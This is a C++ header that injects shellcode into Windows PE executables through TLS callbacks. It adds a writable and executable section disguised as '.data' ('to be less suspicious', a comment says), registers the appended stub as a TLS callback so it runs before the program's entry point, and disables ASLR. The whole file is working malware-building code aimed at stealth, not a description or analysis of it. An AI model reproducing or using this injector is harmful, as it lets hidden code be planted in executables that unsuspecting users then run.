#pragma once
#include <fstream>
#include <windows.h>
#pragma warning(disable:4996)

// Helpful macros to navigate PE file structures
#define getNtHdr(buf) ((IMAGE_NT_HEADERS *)((size_t)buf + ((IMAGE_DOS_HEADER *)buf)->e_lfanew))
#define getSectionArr(buf) ((IMAGE_SECTION_HEADER *)((size_t)getNtHdr(buf) + sizeof(IMAGE_NT_HEADERS)))
#define P2ALIGNUP(size, align) ((((size) / (align)) + 1) * (align))

// Create a new section header in the PE file
PIMAGE_SECTION_HEADER newSection(char* buf) {
    PIMAGE_SECTION_HEADER firstSecHdr = &getSectionArr(buf)[0];
    PIMAGE_SECTION_HEADER finalSecHdr = &getSectionArr(buf)[getNtHdr(buf)->FileHeader.NumberOfSections - 1];
    PIMAGE_SECTION_HEADER creatSecHdr = &getSectionArr(buf)[getNtHdr(buf)->FileHeader.NumberOfSections];

    // Initialize new section with name and characteristics
    memcpy(creatSecHdr->Name, ".data", 8); // Using .data as section name to be less suspicious
    creatSecHdr->Characteristics = IMAGE_SCN_MEM_EXECUTE | IMAGE_SCN_MEM_READ | IMAGE_SCN_MEM_WRITE;

    // Calculate virtual address for the new section
    creatSecHdr->VirtualAddress = P2ALIGNUP(
        finalSecHdr->VirtualAddress + finalSecHdr->Misc.VirtualSize,
        getNtHdr(buf)->OptionalHeader.SectionAlignment
    );

    // Increment the number of sections in the file header
    getNtHdr(buf)->FileHeader.NumberOfSections += 1;

    // Check bounds to ensure we're not overwriting existing data
    return (size_t)creatSecHdr - (size_t)buf < firstSecHdr->PointerToRawData ? creatSecHdr : NULL;
}

// Fix section sizes and save modified executable to file
void fixUp_SaveExeToFile(char* bufToSave, size_t currLen, char* pathToWrite) {
    // Fix virtual sizes of all sections
    for (size_t i = 1; i < getNtHdr(bufToSave)->FileHeader.NumberOfSections; i++)
        getSectionArr(bufToSave)[i - 1].Misc.VirtualSize =
        getSectionArr(bufToSave)[i].VirtualAddress - getSectionArr(bufToSave)[i - 1].VirtualAddress;

    // Update SizeOfImage in the optional header
    getNtHdr(bufToSave)->OptionalHeader.SizeOfImage =
        getSectionArr(bufToSave)[getNtHdr(bufToSave)->FileHeader.NumberOfSections - 1].VirtualAddress +
        getSectionArr(bufToSave)[getNtHdr(bufToSave)->FileHeader.NumberOfSections - 1].Misc.VirtualSize;

    // Disable ASLR by removing DYNAMIC_BASE characteristic
    getNtHdr(bufToSave)->OptionalHeader.DllCharacteristics &= ~(IMAGE_DLLCHARACTERISTICS_DYNAMIC_BASE);

    // Write the modified buffer to the output file
    FILE* fp = fopen(pathToWrite, "wb");
    fwrite(bufToSave, 1, currLen, fp);
    fclose(fp);
}

// Convert Relative Virtual Address (RVA) to file offset
size_t rvaToOffset(char* exeData, size_t RVA) {
    for (size_t i = 0; i < getNtHdr(exeData)->FileHeader.NumberOfSections; i++)
        if (RVA >= getSectionArr(exeData)[i].VirtualAddress &&
            RVA <= getSectionArr(exeData)[i].VirtualAddress + getSectionArr(exeData)[i].Misc.VirtualSize)
            return getSectionArr(exeData)[i].PointerToRawData + (RVA - getSectionArr(exeData)[i].VirtualAddress);
    return 0;
}

// Main TLS injection function
bool tlsInject(char* exeData, char* ptrStubData, size_t appendStubSize, char* pathToWrite) {
    PIMAGE_NT_HEADERS ntHdr = (PIMAGE_NT_HEADERS)((size_t)exeData + PIMAGE_DOS_HEADER(exeData)->e_lfanew);
    PIMAGE_DATA_DIRECTORY tlsDataDir = &ntHdr->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_TLS];
    size_t sakeUsed = 0, fileSakeSize = 0, sectSakeSize = 0;
    char* sakeSecData = new char[0x100 + appendStubSize];

    // Calculate where new data will start in the file
    size_t offset_newDataStart =
        getSectionArr(exeData)[getNtHdr(exeData)->FileHeader.NumberOfSections - 1].PointerToRawData +
        getSectionArr(exeData)[getNtHdr(exeData)->FileHeader.NumberOfSections - 1].SizeOfRawData;

    // Create new section
    auto sakeSection = newSection(exeData);

    PIMAGE_TLS_DIRECTORY imgTlsDir;
    if (!tlsDataDir->VirtualAddress || !tlsDataDir->Size) {
        // If TLS directory doesn't exist, create it
        imgTlsDir = (PIMAGE_TLS_DIRECTORY)sakeSecData;
        memset(imgTlsDir, '\x00', sizeof(*imgTlsDir));
        sakeUsed += sizeof(*imgTlsDir);

        // Set TLS directory fields
        imgTlsDir->AddressOfIndex = getNtHdr(exeData)->OptionalHeader.ImageBase + sakeSection->VirtualAddress;
        imgTlsDir->AddressOfCallBacks = getNtHdr(exeData)->OptionalHeader.ImageBase + sakeSection->VirtualAddress + sakeUsed;

        // Set up callback addresses
        auto addrOfCBackSaveAt = (decltype(imgTlsDir->AddressOfCallBacks)*)(sakeSecData + sakeUsed);
        sakeUsed += sizeof(decltype(imgTlsDir->AddressOfCallBacks)) * 2;
        addrOfCBackSaveAt[0] = getNtHdr(exeData)->OptionalHeader.ImageBase + sakeSection->VirtualAddress + sakeUsed;
        addrOfCBackSaveAt[1] = 0;

        // Update TLS data directory
        tlsDataDir->VirtualAddress = sakeSection->VirtualAddress;
        tlsDataDir->Size = sakeUsed;
    }
    else {
        // If TLS directory exists, append to it
        imgTlsDir = (PIMAGE_TLS_DIRECTORY)((size_t)exeData + rvaToOffset(exeData, tlsDataDir->VirtualAddress));
        auto k = rvaToOffset(exeData, imgTlsDir->AddressOfCallBacks - getNtHdr(exeData)->OptionalHeader.ImageBase);
        auto addrOfCBackSaveAt = (decltype(imgTlsDir->AddressOfCallBacks)*)((size_t)exeData + k);

        // Find end of callback array and add new callback
        for (; *addrOfCBackSaveAt; addrOfCBackSaveAt++) if (!*addrOfCBackSaveAt) break;
        *addrOfCBackSaveAt++ = getNtHdr(exeData)->OptionalHeader.ImageBase + sakeSection->VirtualAddress + sakeUsed;
        *addrOfCBackSaveAt = 0;
    }

    // Calculate sizes with proper alignment
    fileSakeSize = P2ALIGNUP((sakeUsed + appendStubSize), ntHdr->OptionalHeader.FileAlignment);
    sectSakeSize = P2ALIGNUP((sakeUsed + appendStubSize), ntHdr->OptionalHeader.SectionAlignment);

    // Update new section header
    sakeSection->PointerToRawData = offset_newDataStart;
    sakeSection->SizeOfRawData = fileSakeSize;
    sakeSection->Misc.VirtualSize = sectSakeSize;

    // Create new executable buffer with injected code
    char* outExeBuf = new char[offset_newDataStart + fileSakeSize];
    memcpy(outExeBuf, exeData, offset_newDataStart);                       // Copy original PE
    memcpy(outExeBuf + offset_newDataStart, sakeSecData, sakeUsed);        // Copy TLS structures
    memcpy(outExeBuf + offset_newDataStart + sakeUsed, ptrStubData, appendStubSize); // Copy shellcode

    // Save the modified executable
    fixUp_SaveExeToFile(outExeBuf, offset_newDataStart + fileSakeSize, pathToWrite);
    return true;
}